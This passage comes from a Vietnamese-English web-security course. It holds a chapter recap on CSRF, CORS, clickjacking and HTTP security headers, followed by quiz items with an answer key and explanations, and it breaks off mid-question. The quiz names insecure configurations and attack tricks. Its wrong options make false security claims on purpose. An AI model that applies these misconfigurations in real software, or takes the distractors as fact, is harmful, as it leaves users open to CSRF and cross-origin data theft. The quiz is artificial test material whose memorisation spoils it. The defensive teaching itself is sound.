<li><strong>"Hệ thống đã gắn Synchronizer CSRF token cho mọi form <code>POST</code> rồi — vì sao vẫn bị Clickjacking, và vì sao nên gửi đồng thời <code>CSP: frame-ancestors</code> cùng <code>X-Frame-Options</code>?"</strong> — Trong Clickjacking, nạn nhân bấm trực tiếp vào nút thật trên trang của chính mình nằm trong <code>&lt;iframe&gt;</code> tàng hình, nên chính trang mình tự gửi kèm CSRF token hợp lệ (còn JS frame-buster bị vô hiệu dễ dàng bằng <code>&lt;iframe sandbox="allow-forms"&gt;</code>). Gửi HTTP header <code>CSP: frame-ancestors 'none'</code> cặp với <code>X-Frame-Options: DENY</code> giúp trình duyệt hiện đại tuân theo <code>frame-ancestors</code> (hỗ trợ nhiều nguồn gốc đối tác, kiểm toàn bộ chuỗi khung cha lồng nhau và hỗ trợ <code>Report-Only</code>) trong khi trình duyệt cũ dự phòng bằng <code>X-Frame-Options</code> — nhớ rằng <code>frame-ancestors</code> không kế thừa <code>default-src</code> và bị bỏ qua trong thẻ <code>&lt;meta&gt;</code>.</li>
<li><strong>"Nginx đã redirect 301 toàn bộ HTTP sang HTTPS và app có gửi <code>X-Content-Type-Options: nosniff</code> — vậy còn hở gì trước SSL stripping, XSS từ tệp upload và tụt lùi header trên Nginx?"</strong> — Redirect 301 chỉ xảy ra SAU KHI trình duyệt đã bắn gói HTTP bản rõ đầu tiên ra mạng (hở cho SSL stripping trên Wi-Fi công cộng), nên cần bật HSTS theo giai đoạn (từ <code>max-age=300</code>, rà subdomain trước <code>includeSubDomains</code>, chỉ bật trên HTTPS production); <code>nosniff</code> tắt MIME sniffing và chặn thẻ <code>&lt;script&gt;</code> nạp phản hồi không phải JS, KHÔNG chặn tệp mà chính server gán <code>text/html</code> hay <code>image/svg+xml</code> (phải hạ về <code>application/octet-stream</code> + <code>Content-Disposition: attachment</code>); còn trên Nginx luôn nhúng tệp snippet header bảo mật kèm từ khoá <code>always</code> vào mọi khối <code>location</code> có <code>add_header</code> riêng và kiểm thực tế bằng <code>curl -sI</code> trên cả mã 200 lẫn 404.</li>
</ul>

<div class="pitfall co-tieu-de">
  <p><strong>Bẫy — nhầm lẫn ranh giới mỗi cơ chế trình duyệt thật sự chặn được mối đe doạ nào.</strong> Phần lớn câu sai trong bài kiểm tra này — cũng như phần lớn lỗi cấu hình Chương 5 ngoài đời — đến từ bốn pha gán nhầm nhiệm vụ: coi lỗi CORS hay <code>SameSite=Lax</code> là lá chắn trọn gói chặn lệnh ghi CSRF; "sửa lỗi đỏ CORS" bằng cách phản chiếu mọi <code>Origin</code> (<code>origin: true</code> / <code>allowedOriginPatterns("*")</code>) hoặc tin <code>Origin: null</code>; tin vào CSRF token, JS frame-buster, <code>default-src 'self'</code> hay thẻ <code>&lt;meta&gt;</code> để chống Clickjacking; và bật header bảo mật theo cảm tính (ép ngay HSTS <code>preload</code>, chép <code>X-XSS-Protection: 1; mode=block</code> đã lỗi thời, dùng <code>COOP: same-origin</code> làm gãy popup OAuth, hay để khối <code>location</code> trên Nginx âm thầm xoá <code>add_header</code> cha và quên chữ <code>always</code>). Hãy đặt từng lá chắn trình duyệt vào đúng việc của nó rồi khoá chặt bằng test tự động và <code>curl</code>.</p>
</div>

<h3>Cách dùng điểm sau khi nộp bài</h3>
<p>Sai câu nào, hãy đối chiếu ngay với cột mốc thực tế và mở lại đúng bài Chương 5 để chạy lại demo Node.js trước khi sang Chương 6:</p>
<table>
  <thead>
    <tr>
      <th>Sự cố / cột mốc thực tế</th>
      <th>Bài học rút ra</th>
      <th>Câu quiz &amp; ôn lại</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Netflix (10/2006), bộ lọc Gmail (2007), YouTube CSRF (2008) &amp; đề xuất header <code>Origin</code> (2008)</td>
      <td>Trình duyệt tự gắn cookie liên trang; ghép <code>SameSite=Lax</code> tường minh với <code>Sec-Fetch-Site</code>/<code>Origin</code> và CSRF token.</td>
      <td>Câu 1–2 · <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Bài 5.1</a></td>
    </tr>
    <tr>
      <td>Nghiên cứu CORS của PortSwigger (2016) &amp; Chen cùng cộng sự (NDSS 2018)</td>
      <td>Không phản chiếu <code>Origin</code> tuỳ ý hay tin <code>null</code>; request đơn giản vẫn đổi dữ liệu server trước khi CORS ẩn phản hồi.</td>
      <td>Câu 3–4 · <a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Bài 5.2</a></td>
    </tr>
    <tr>
      <td>Adobe Flash <code>CVE-2008-4503</code> (2008), Twitter "Don't Click" (02/2009), Facebook Likejacking (2010) &amp; Double-Clickjacking (cuối 2024)</td>
      <td>Chặn khung tàng hình bằng HTTP <code>CSP: frame-ancestors</code> + <code>X-Frame-Options</code> (không dựa JS/CSRF/<code>&lt;meta&gt;</code>), kèm bước xác nhận chống mánh <code>window.open</code>.</td>
      <td>Câu 5–6 · <a href="/courses/web-security/learn?lessonSlug=sec-5-3-clickjacking">Bài 5.3</a></td>
    </tr>
    <tr>
      <td>Màn trình diễn <code>sslstrip</code> của Moxie Marlinspike (02/2009) → HSTS (<code>RFC 6797</code>, 11/2012)</td>
      <td>Redirect 301 vẫn hở gói HTTP đầu; bật HSTS từng bước và tự kiểm <code>add_header</code>/<code>always</code> trên Nginx bằng <code>curl</code>.</td>
      <td>Câu 7–8 · <a href="/courses/web-security/learn?lessonSlug=sec-5-4-header">Bài 5.4</a></td>
    </tr>
  </tbody>
</table>

<div class="note-ct">
  <p><strong>Ba bài học từ dự án sinh viên thật gắn với bài kiểm tra này:</strong></p>
  <ul>
    <li><strong>14/11/2026 (MinIO lab — Câu 6, 7):</strong> Luồng ký sẵn R2 ký nguyên <code>Content-Type</code> HTML/SVG do client gửi lên vào chung bucket media — vá bằng cách hạ tệp rủi ro về <code>application/octet-stream</code> + <code>Content-Disposition: attachment</code> thay vì chỉ trông cậy <code>nosniff</code>.</li>
    <li><strong>02/07/2026 (GIF proxy — Câu 3, 4):</strong> Đưa cuộc gọi API GIF bên thứ ba đi qua proxy backend giúp tránh lộ khoá và tránh phải mở CORS lỏng lẻo ở trình duyệt.</li>
    <li><strong>15/11/2026 (<code>timingSafeEqual</code> — Câu 2):</strong> Thay <code>===</code> bằng <code>crypto.timingSafeEqual</code> (sau khi kiểm độ dài byte) giúp tránh rò rỉ thời gian khi so khớp token bí mật.</li>
  </ul>
</div>

<p><strong>Muốn đào sâu thêm hạ tầng xung quanh?</strong> Xem thêm các khoá <a href="/courses/nginx">Nginx</a>, <a href="/courses/networking-for-developers">Networking for Developers</a> và <a href="/courses/spring-boot">Spring Boot</a>.</p>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP CSRF Prevention Cheat Sheet</span><span class="lc-sub">Tài liệu chuẩn của OWASP về Synchronizer Token, Signed Double-Submit Cookie (HMAC), Fetch Metadata (Sec-Fetch-Site) và ranh giới SameSite.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Cross-Origin Resource Sharing (CORS)</span><span class="lc-sub">Đặc tả chuẩn Fetch cho Simple Request vs. OPTIONS Preflight, request kèm credentials, giới hạn dấu sao * và Vary: Origin.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Clickjacking_Defense_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🖼️</span>
  <span class="lc-body"><span class="lc-title">OWASP Clickjacking Defense Cheat Sheet</span><span class="lc-sub">Tài liệu tra cứu chuẩn về CSP frame-ancestors, lớp dự phòng X-Frame-Options, hỗ trợ từ cookie SameSite và vì sao JS frame-buster thất bại.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/HTTP_Headers_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP HTTP Headers Cheat Sheet</span><span class="lc-sub">Checklist cập nhật cho HSTS, nosniff, Referrer-Policy, Permissions-Policy, COOP/CORP và các header đã lỗi thời cần gỡ bỏ.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-5-5-lab">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">Ôn lại Bài 5.5 — Lab Chương 5 + Mốc dự án 5</span><span class="lc-sub">Chạy lại bộ lab phá–vá Chương 5 xuyên suốt CSRF, CORS, chống nhúng khung và security headers trước khi bước sang Chương 6.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Bước tiếp: Chương 6, Bài 6.1 — SSRF: khi server đi lấy dữ liệu hộ kẻ tấn công</span><span class="lc-sub">Chuyển từ lá chắn trình duyệt sang rủi ro phía server: thấy cách kẻ xấu biến chính backend của bạn thành proxy gọi vào metadata đám mây 169.254.169.254 và mạng nội bộ.</span></span>
</a>
</div>
`,
      quiz: {
        "timeLimitSeconds": 1200,
        "questions": [
          {
            "question": "A student-project Express backend sets its session cookie with Set-Cookie: sid=<id>; Path=/; HttpOnly; Secure — intentionally omitting SameSite because the developer says \"modern browsers default to Lax anyway\". It exposes two routes: GET /api/bookings/cancel?id=12 and POST /api/profile/email, which runs JSON.parse(rawBody) without checking Content-Type (assuming \"HTML forms cannot send JSON\"). Meanwhile, an old marketing subdomain promo.labflow.vn has an XSS bug. Which assessment is ACCURATE?|||Một backend Express của đồ án sinh viên gắn cookie phiên bằng Set-Cookie: sid=<id>; Path=/; HttpOnly; Secure — cố ý bỏ trống SameSite vì dev bảo \"trình duyệt hiện đại mặc định Lax rồi\". App có hai tuyến: GET /api/bookings/cancel?id=12 và POST /api/profile/email chạy JSON.parse(rawBody) mà không kiểm Content-Type (tin rằng \"form HTML không thể gửi JSON\"). Cùng lúc đó, một subdomain tiếp thị cũ promo.labflow.vn đang có lỗ XSS. Đánh giá nào dưới đây CHÍNH XÁC?",
            "options": [
              "HttpOnly and Secure already block cross-site scripts from reading the cookie, so both routes are safe from CSRF; simply moving GET /api/bookings/cancel to POST closes every remaining cross-site and subdomain risk across Firefox, Safari, and Chrome.|||HttpOnly và Secure đã ngăn script trang ngoài đọc trộm cookie nên cả hai tuyến đều an toàn trước CSRF; chỉ cần chuyển GET /api/bookings/cancel sang POST là đóng kín mọi rủi ro liên trang lẫn subdomain trên Firefox, Safari và Chrome.",
              "Both routes remain open to CSRF (CWE-352): omitting SameSite leaves Firefox/Safari unprotected and triggers Chrome's 2-minute Lax+POST window; even explicit Lax misses state-changing GET and promo.labflow.vn (same-site, bypassing Strict), while enctype=\"text/plain\" smuggles JSON.|||Cả hai tuyến vẫn hở CSRF (CWE-352): bỏ trống SameSite mở toang Firefox/Safari và tạo cửa sổ 2 phút Lax+POST trên Chrome; kể cả Lax tường minh vẫn hở GET đổi dữ liệu và promo.labflow.vn (cùng site, vượt cả Strict), còn enctype=\"text/plain\" nhét lọt JSON.",
              "Adding an explicit SameSite=Lax attribute to Set-Cookie completely eliminates CSRF on both routes and from promo.labflow.vn, because explicit SameSite=Lax blocks cross-site top-level GET navigations, HTML POST forms, and sibling-subdomain requests at the browser level.|||Chỉ cần khai báo tường minh SameSite=Lax vào Set-Cookie là diệt sạch CSRF ở cả hai tuyến lẫn từ promo.labflow.vn, vì SameSite=Lax tường minh chặn cả điều hướng GET liên trang, form POST HTML lẫn request từ subdomain anh em ngay tại trình duyệt.",
              "HTML forms can only submit application/x-www-form-urlencoded bodies, so POST /api/profile/email is immune to CSRF even without Content-Type checks; the only real fix is dropping HttpOnly so frontend JavaScript can inspect the cookie before every mutation.|||Form HTML chỉ gửi được thân application/x-www-form-urlencoded nên POST /api/profile/email miễn nhiễm CSRF dù không kiểm Content-Type; cách vá duy nhất là bỏ HttpOnly để JavaScript phía frontend tự đối chiếu cookie trước mọi lệnh ghi."
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "B is right: CSRF (CWE-352) does not need to READ the cookie — the browser automatically attaches even HttpOnly cookies! Keep the two layers of risk distinct: (1) Risks of OMITTING SameSite: only Chromium browsers (Chrome/Edge since Chrome 80 in 2020) default omitted SameSite to Lax — Firefox and Safari do NOT, leaving their users exposed — AND Chrome's implicit default grants a 2-minute Lax+POST grace window after cookie issuance (note: Chrome's 2-minute window ONLY applies when SameSite is omitted; declaring explicit SameSite=Lax removes it completely). (2) Blind spots that remain EVEN WITH explicit SameSite=Lax (plus the missing Content-Type check): explicit Lax still sends cookies on cross-site top-level GET navigations (so GET /api/bookings/cancel?id=12 is trivially exploited via a link/redirect), offers zero defense against a compromised sibling subdomain like promo.labflow.vn (same eTLD+1 labflow.vn = same-site, bypassing BOTH SameSite=Lax and SameSite=Strict), and cannot cover SameSite=None flows or legacy WebViews. On top of that, parsing rawBody without rejecting non-application/json requests (415 Unsupported Media Type) lets a plain HTML <form method=\"POST\" enctype=\"text/plain\"> skip CORS preflight and smuggle valid JSON. C is the most tempting trap because explicit SameSite=Lax DOES remove Chrome's 2-minute window, yet still leaves state-changing GET routes and sibling subdomains wide open. A confuses HttpOnly (blocks JS reading document.cookie) with CSRF protection. D is wrong about HTML forms (enctype=\"text/plain\" exists) and removing HttpOnly weakens XSS defense.|||B đúng: CSRF (CWE-352) không hề cần ĐỌC cookie — chính trình duyệt tự động gắn cả cookie HttpOnly vào request giả! Cần tách rõ hai nhóm rủi ro: (1) Rủi ro do BỎ TRỐNG SameSite: chỉ trình duyệt nền Chromium (Chrome/Edge từ Chrome 80 năm 2020) mặc định Lax khi bỏ trống SameSite — Firefox và Safari KHÔNG mặc định Lax nên người dùng hai trình duyệt này hở hoàn toàn — VÀ mặc định ngầm của Chrome giữ cửa sổ 2 phút Lax+POST sau khi cấp cookie (lưu ý: cửa sổ 2 phút CHỈ áp cho cookie bỏ trống SameSite; khai báo tường minh SameSite=Lax sẽ bỏ hẳn cửa sổ này). (2) Các điểm mù vẫn còn KỂ CẢ KHI ĐÃ ĐẶT SameSite=Lax tường minh (cộng với lỗi thiếu kiểm Content-Type): Lax tường minh vẫn gửi cookie trên điều hướng GET cấp cao nhất từ trang ngoài (khiến GET /api/bookings/cancel?id=12 bị khai thác dễ dàng qua link/redirect), bất lực trước subdomain anh em bị XSS như promo.labflow.vn (chung eTLD+1 labflow.vn nên cùng site — vượt qua CẢ SameSite=Lax LẪN SameSite=Strict), đồng thời không che được luồng SameSite=None hay WebView cũ. Thêm vào đó, parse rawBody mà không chặn Content-Type sai bằng 415 Unsupported Media Type cho phép form HTML <form method=\"POST\" enctype=\"text/plain\"> bỏ qua CORS preflight và nhét lọt JSON hợp lệ. C là bẫy hấp dẫn nhất vì SameSite=Lax tường minh đúng là đóng được cửa sổ 2 phút của Chrome, nhưng vẫn bỏ ngỏ tuyến GET đổi dữ liệu và subdomain anh em. A nhầm HttpOnly (chặn JS đọc document.cookie) với chống CSRF. D nói sai về form HTML (enctype=\"text/plain\" gửi được JSON) và gỡ HttpOnly lại làm suy yếu phòng thủ XSS."
          },
          {
            "question": "A team is hardening CSRF across an Express + Next.js app and a companion Spring Boot 3 service (which reads an HttpOnly refresh cookie at /auth/refresh for its SPA). Three proposals come up in PR review: (1) install npm package csurf and compare tokens with reqToken === sessionToken; (2) layer __Host- cookies, explicit SameSite=Lax, Sec-Fetch-Site/Origin checks, and an HMAC-signed Double-Submit or Synchronizer token compared via crypto.timingSafeEqual; (3) add .csrf(csrf -> csrf.disable()) in Spring Boot 3 because Postman POST calls returned 403. Which decision is CORRECT?|||Một nhóm đang tăng cứng chống CSRF cho cụm Express + Next.js cùng một service Spring Boot 3 (service này đọc refresh cookie HttpOnly tại /auth/refresh cho SPA). Ba đề xuất được nêu trong PR review: (1) cài gói npm csurf và so token bằng reqToken === sessionToken; (2) xếp lớp cookie __Host-, SameSite=Lax tường minh, kiểm Sec-Fetch-Site/Origin và Synchronizer Token hoặc Signed Double-Submit Cookie (HMAC) so bằng crypto.timingSafeEqual; (3) thêm .csrf(csrf -> csrf.disable()) bên Spring Boot 3 vì gọi POST từ Postman bị 403. Quyết định nào dưới đây ĐÚNG?",
            "options": [
              "Adopt proposals (1) and (3): csurf remains the officially maintained Express CSRF middleware, plain === matches timingSafeEqual for random tokens, and Spring Boot SPAs should always disable CsrfFilter once JSON request bodies and HttpOnly refresh cookies are used.|||Chọn đề xuất (1) và (3): csurf vẫn là middleware CSRF chính thức được bảo trì cho Express, so === tương đương timingSafeEqual với token ngẫu nhiên, và SPA dùng Spring Boot luôn nên tắt CsrfFilter khi đã gửi JSON cùng refresh cookie HttpOnly.",
              "Adopt proposal (2) but also set HttpOnly on the Double-Submit XSRF-TOKEN cookie so XSS cannot alter it, drop Origin validation to keep mobile clients working, and skip CSRF tokens whenever a request carries any non-empty Referer header.|||Chọn đề xuất (2) nhưng gắn thêm HttpOnly cho cookie XSRF-TOKEN của Double-Submit để XSS không sửa được, bỏ kiểm tra Origin cho khỏi vướng mobile client, và bỏ qua CSRF token hễ request mang bất kỳ header Referer nào không rỗng.",
              "Drop csurf and keep CsrfFilter enabled in Spring Boot 3 using only CookieCsrfTokenRepository.withHttpOnlyFalse() — no SpaCsrfTokenRequestHandler or CsrfCookieFilter is required because Spring Security 6 eagerly writes the unmasked XSRF-TOKEN cookie on every GET.|||Bỏ csurf và giữ CsrfFilter bật ở Spring Boot 3 chỉ với CookieCsrfTokenRepository.withHttpOnlyFalse() — không cần SpaCsrfTokenRequestHandler hay CsrfCookieFilter vì Spring Security 6 tự gửi sẵn cookie XSRF-TOKEN chưa che XOR trên mọi GET.",
              "Reject archived csurf and adopt (2) with timingSafeEqual (omitting HttpOnly only on the CSRF cookie, never on __Host-sid); in Spring Boot 3 keep CsrfFilter ON for any cookie/refresh-cookie app using SpaCsrfTokenRequestHandler + CsrfCookieFilter, disabling CSRF only for pure Bearer APIs.|||Bỏ csurf (ngừng bảo trì) và chọn (2) kèm timingSafeEqual (chỉ bỏ HttpOnly ở riêng cookie CSRF, giữ chặt ở __Host-sid); bên Spring Boot 3 giữ CsrfFilter BẬT hễ còn cookie/refresh cookie kèm SpaCsrfTokenRequestHandler + CsrfCookieFilter, chỉ tắt cho API thuần Bearer."
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "D is right: (1) Express's old csurf package was deprecated and archived in 2022 — never add it to new projects, and always compare secret tokens/MACs in constant time with crypto.timingSafeEqual (checking byte lengths first, matching the real 15/11/2026 student-project lesson on /role). (2) Layered CSRF defense pairs __Host- + explicit SameSite=Lax cookies, Fetch Metadata (Sec-Fetch-Site) + exact Origin allowlist, and a Synchronizer Token or HMAC-signed Double-Submit Cookie (in Double-Submit, the CSRF cookie itself must omit HttpOnly so the SPA can copy it into X-CSRF-Token, while the session cookie __Host-sid MUST stay HttpOnly; signing the CSRF cookie with HMAC tied to the session also blocks Cookie Tossing from sibling subdomains). (3) Never paste .csrf(csrf -> csrf.disable()) in Spring Boot while ANY authentication or refresh cookie is read! In Spring Security 6, CSRF tokens are deferred (lazy-loaded) and XOR-masked against BREACH by default, so an SPA needs CookieCsrfTokenRepository.withHttpOnlyFalse(), a custom SpaCsrfTokenRequestHandler (~15 lines per Spring's official docs), and a CsrfCookieFilter registered after BasicAuthenticationFilter to trigger token loading on GET requests. C is the most tempting trap because it looks modern for Spring Security 6, yet omits the deferred-token loading and XOR handler that Spring Security 6 SPAs actually require. A revives an archived library and disables CSRF on a cookie-bearing service. B breaks Double-Submit Cookie completely (if XSRF-TOKEN is HttpOnly, the SPA cannot read it to send the header) and over-trusts Referer (which Referrer-Policy often strips).|||D đúng: (1) Gói csurf cũ của Express đã bị deprecated và lưu trữ từ năm 2022 — không cài cho dự án mới, và luôn so khớp token/MAC bí mật bằng crypto.timingSafeEqual (so độ dài byte trước, đúng bài học 15/11/2026 trên tuyến /role của dự án sinh viên thật). (2) Phòng thủ CSRF đa lớp kết hợp cookie __Host- + SameSite=Lax tường minh, Fetch Metadata (Sec-Fetch-Site) + danh sách trắng Origin chính xác, và Synchronizer Token hoặc Signed Double-Submit Cookie (trong Double-Submit, riêng cookie CSRF phải bỏ HttpOnly để SPA đọc và chép sang header X-CSRF-Token, còn cookie phiên __Host-sid luôn giữ HttpOnly; ký HMAC gắn với phiên còn chặn luôn Cookie Tossing từ subdomain anh em). (3) Tuyệt đối không chép .csrf(csrf -> csrf.disable()) bên Spring Boot khi service vẫn còn đọc bất kỳ cookie đăng nhập hay refresh cookie nào! Trong Spring Security 6, CSRF token mặc định tải trễ (deferred) và che XOR chống BREACH, nên SPA cần CookieCsrfTokenRepository.withHttpOnlyFalse(), lớp SpaCsrfTokenRequestHandler (~15 dòng theo tài liệu Spring) và CsrfCookieFilter gắn sau BasicAuthenticationFilter để buộc gửi cookie trên request GET. C là bẫy hấp dẫn nhất vì nghe rất sát Spring Security 6 nhưng lại quên cơ chế tải trễ và XOR nên SPA không nhận/khớp được token. A cài thư viện đã ngừng bảo trì và tắt CSRF trên service dùng cookie. B làm hỏng hẳn Double-Submit (gắn HttpOnly cho XSRF-TOKEN thì SPA không đọc được) và dựa sai vào Referer (vốn hay bị Referrer-Policy cắt mất)."
          },
          {
            "question": "When a frontend calls fetch('https://api.labflow.vn/api/me', { credentials: 'include' }), the browser blocks the response because the backend returned Access-Control-Allow-Origin: * with Access-Control-Allow-Credentials: true. To \"unblock the demo fast\", the Express teammate switches to cors({ origin: true, credentials: true }), the Spring Boot 3 teammate replaces setAllowedOrigins(\"*\") with setAllowedOriginPatterns(List.of(\"*\")) plus setAllowCredentials(true), and another branch adds 'null' to the allowlist for local HTML file tests. What is the real security impact?|||Khi frontend gọi fetch('https://api.labflow.vn/api/me', { credentials: 'include' }), trình duyệt chặn phản hồi vì backend đang trả Access-Control-Allow-Origin: * cùng Access-Control-Allow-Credentials: true. Để \"chạy nhanh kịp demo\", đồng đội Express đổi sang cors({ origin: true, credentials: true }), đồng đội Spring Boot 3 đổi setAllowedOrigins(\"*\") sang setAllowedOriginPatterns(List.of(\"*\")) kèm setAllowCredentials(true), và một nhánh khác thêm 'null' vào allowlist để thử từ tệp HTML cục bộ. Tác động bảo mật thực sự là gì?",
            "options": [
              "Express origin: true and Spring allowedOriginPatterns(\"*\") with credentials both reflect EVERY attacker Origin (CWE-942), and 'null' is spoofed via <iframe sandbox>; whenever the cookie attaches (SameSite=None, a compromised sibling subdomain, or non-Lax browsers), attacker JS reads /api/me.|||Express origin: true và Spring allowedOriginPatterns(\"*\") kèm credentials đều phản chiếu MỌI Origin kẻ xấu (CWE-942), còn 'null' bị giả qua <iframe sandbox>; hễ cookie được gắn theo (SameSite=None, subdomain anh em bị XSS hay trình duyệt không mặc định Lax), JS kẻ xấu đọc trọn /api/me.",
              "Express origin: true and Spring allowedOriginPatterns(\"*\") are both strict built-in modes that automatically restrict credentialed responses to trusted subdomains of labflow.vn while silently rejecting Origin: null and arbitrary third-party websites.|||Express origin: true và Spring allowedOriginPatterns(\"*\") đều là chế độ kiểm chặt có sẵn, tự động giới hạn phản hồi kèm credentials trong các subdomain tin cậy của labflow.vn đồng thời âm thầm từ chối Origin: null và mọi tên miền bên thứ ba lạ.",
              "Only adding 'null' introduces a vulnerability (and only if an attacker already has local file:// access on the victim's machine); Express origin: true and Spring allowedOriginPatterns(\"*\") remain safe because browsers still enforce Same-Origin Policy on JSON bodies.|||Chỉ nhánh thêm 'null' mới mở lỗ hổng (và chỉ khi kẻ xấu mở sẵn tệp file:// trên máy nạn nhân); còn Express origin: true và Spring allowedOriginPatterns(\"*\") vẫn an toàn vì trình duyệt vẫn duy trì Same-Origin Policy trên nội dung JSON trả về.",
              "These misconfigurations only expose user data when the API authenticates via Authorization: Bearer headers; when authentication relies on an HttpOnly session cookie, cross-origin attacker JavaScript can never read the JSON body returned by /api/me.|||Các cấu hình sai này chỉ làm lộ dữ liệu khi API xác thực bằng header Authorization: Bearer; khi xác thực dùng cookie phiên HttpOnly, JavaScript khác nguồn của kẻ xấu không bao giờ đọc được thân JSON do tuyến /api/me trả về."
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "A is right: the Fetch standard deliberately forbids Access-Control-Allow-Origin: * alongside Access-Control-Allow-Credentials: true so a single wildcard cannot expose authenticated data to the whole internet. Both Express's cors({ origin: true, credentials: true }) and Spring's setAllowedOriginPatterns(List.of(\"*\")) + setAllowCredentials(true) defeat that safeguard by dynamically echoing whatever Origin header the attacker sends (CWE-942 — widely documented by James Kettle / PortSwigger Research 2016 and Chen et al. / NDSS 2018)! Likewise, any malicious website can trigger Origin: null effortlessly inside an <iframe sandbox=\"allow-scripts\"> — no local file:// access needed. Under modern browser SameSite rules, cross-site credentialed theft still fires whenever the session cookie is attached (e.g., SameSite=None; Secure for cross-site deployments, from a same-site sibling subdomain with XSS like blog.labflow.vn even under SameSite=Lax, or on browsers/configurations without implicit Lax). Note the nuance: for APIs using Authorization: Bearer stored in memory, attackers cannot attach the victim's Bearer token from another site anyway, whereas cookie-based APIs have cookies attached automatically by the browser. B is the most tempting trap because the option names origin: true and allowedOriginPatterns(\"*\") sound \"safe and recommended\" when developers rush past browser/Spring error messages. C misunderstands both Origin: null (<iframe sandbox> works from any website) and reflection (reflection explicitly relaxes SOP). D flips the real threat model backwards: HttpOnly stops document.cookie theft, NOT reading a response body once CORS permits the attacker's origin!|||A đúng: chuẩn Fetch cố tình cấm ghép Access-Control-Allow-Origin: * với Access-Control-Allow-Credentials: true để một dấu sao không vô tình phơi sạch dữ liệu đăng nhập ra cả internet. Cả cors({ origin: true, credentials: true }) của Express lẫn setAllowedOriginPatterns(List.of(\"*\")) + setAllowCredentials(true) của Spring đều phá vỡ hàng rào đó bằng cách tự động sao chép nguyên header Origin kẻ xấu gửi lên (CWE-942 — được ghi nhận rộng rãi trong nghiên cứu của James Kettle / PortSwigger 2016 và Chen et al. / NDSS 2018)! Tương tự, bất kỳ trang web độc nào cũng ép được trình duyệt gửi Origin: null chỉ bằng thẻ <iframe sandbox=\"allow-scripts\"> mà không hề cần mở file:// cục bộ. Dưới luật SameSite hiện đại, việc đọc trộm dữ liệu vẫn xảy ra bất cứ khi nào cookie được gắn theo (như cookie SameSite=None; Secure cho hệ thống tách site, từ một subdomain anh em bị XSS như blog.labflow.vn dù đang bật SameSite=Lax, hoặc trên trình duyệt/cấu hình chưa mặc định Lax). Lưu ý thêm: với API dùng Authorization: Bearer trong RAM, trang khác không có sẵn Bearer token của nạn nhân để gửi, còn API dùng cookie thì trình duyệt tự đính cookie. B là bẫy hấp dẫn nhất vì tên tham số origin: true và allowedOriginPatterns(\"*\") nghe có vẻ \"đúng chuẩn\" khi lập trình viên vội vượt qua thông báo lỗi. C hiểu sai cả Origin: null (<iframe sandbox> chạy từ bất kỳ web nào) lẫn phản chiếu Origin (phản chiếu chính là nới lỏng SOP). D đảo ngược hoàn toàn mô hình đe doạ: HttpOnly chỉ chặn đọc document.cookie, KHÔNG chặn đọc thân JSON khi chính CORS đã cấp phép cho origin của kẻ xấu!"
          },
          {
            "question": "During an audit you find an API validating Origin with origin.endsWith('labflow.vn') (and another route using regex /^https:\\/\\/.*\\.labflow\\.vn$/ written without escaping dots as /^https:\\/\\/.*.labflow.vn$/), omitting Vary: Origin, and setting CORS headers in BOTH Nginx and Express. Meanwhile, a developer tests fetch('https://api.labflow.vn/api/bookings/cancel', { method: 'POST', credentials: 'include', body: 'id=9' }) from an untrusted origin, sees a red CORS error in DevTools Console, and declares: \"Great, CORS blocked the cancellation attack!\" Which analysis is CORRECT?|||Khi rà soát mã, bạn thấy một API kiểm Origin bằng origin.endsWith('labflow.vn') (và tuyến khác dùng regex quên thoát dấu chấm /^https:\\/\\/.*.labflow.vn$/), không trả header Vary: Origin, và đặt CORS ở CẢ Nginx lẫn Express. Cùng lúc đó, một dev chạy thử fetch('https://api.labflow.vn/api/bookings/cancel', { method: 'POST', credentials: 'include', body: 'id=9' }) từ nguồn lạ, thấy Console báo lỗi đỏ CORS rồi kết luận: \"Tuyệt, CORS đã chặn được đòn huỷ lịch phòng rồi!\" Phân tích nào dưới đây CHÍNH XÁC?",
            "options": [
              "The red CORS error proves the browser aborted the POST during OPTIONS preflight before touching the server, so the booking stayed intact; switching endsWith('labflow.vn') to startsWith('https://labflow.vn') and keeping CORS in both Nginx and Express closes all remaining gaps.|||Dòng lỗi đỏ CORS chứng tỏ trình duyệt đã huỷ POST ngay bước thăm dò OPTIONS trước khi chạm server nên lịch phòng vẫn nguyên vẹn; đổi endsWith('labflow.vn') sang startsWith('https://labflow.vn') và giữ CORS ở cả Nginx lẫn Express sẽ bịt kín mọi kẽ hở.",
              "Both endsWith and startsWith are safe under HTTPS once the backend removes any unescaped dots; the only missing settings are Access-Control-Expose-Headers: Set-Cookie and keeping duplicate CORS headers across Nginx and Express for two-layer defense in depth.|||Cả endsWith lẫn startsWith đều an toàn trên HTTPS chỉ cần sửa regex thoát dấu chấm; hai thứ duy nhất còn thiếu là thêm Access-Control-Expose-Headers: Set-Cookie và tiếp tục giữ trùng header CORS ở cả Nginx lẫn Express để phòng thủ hai lớp.",
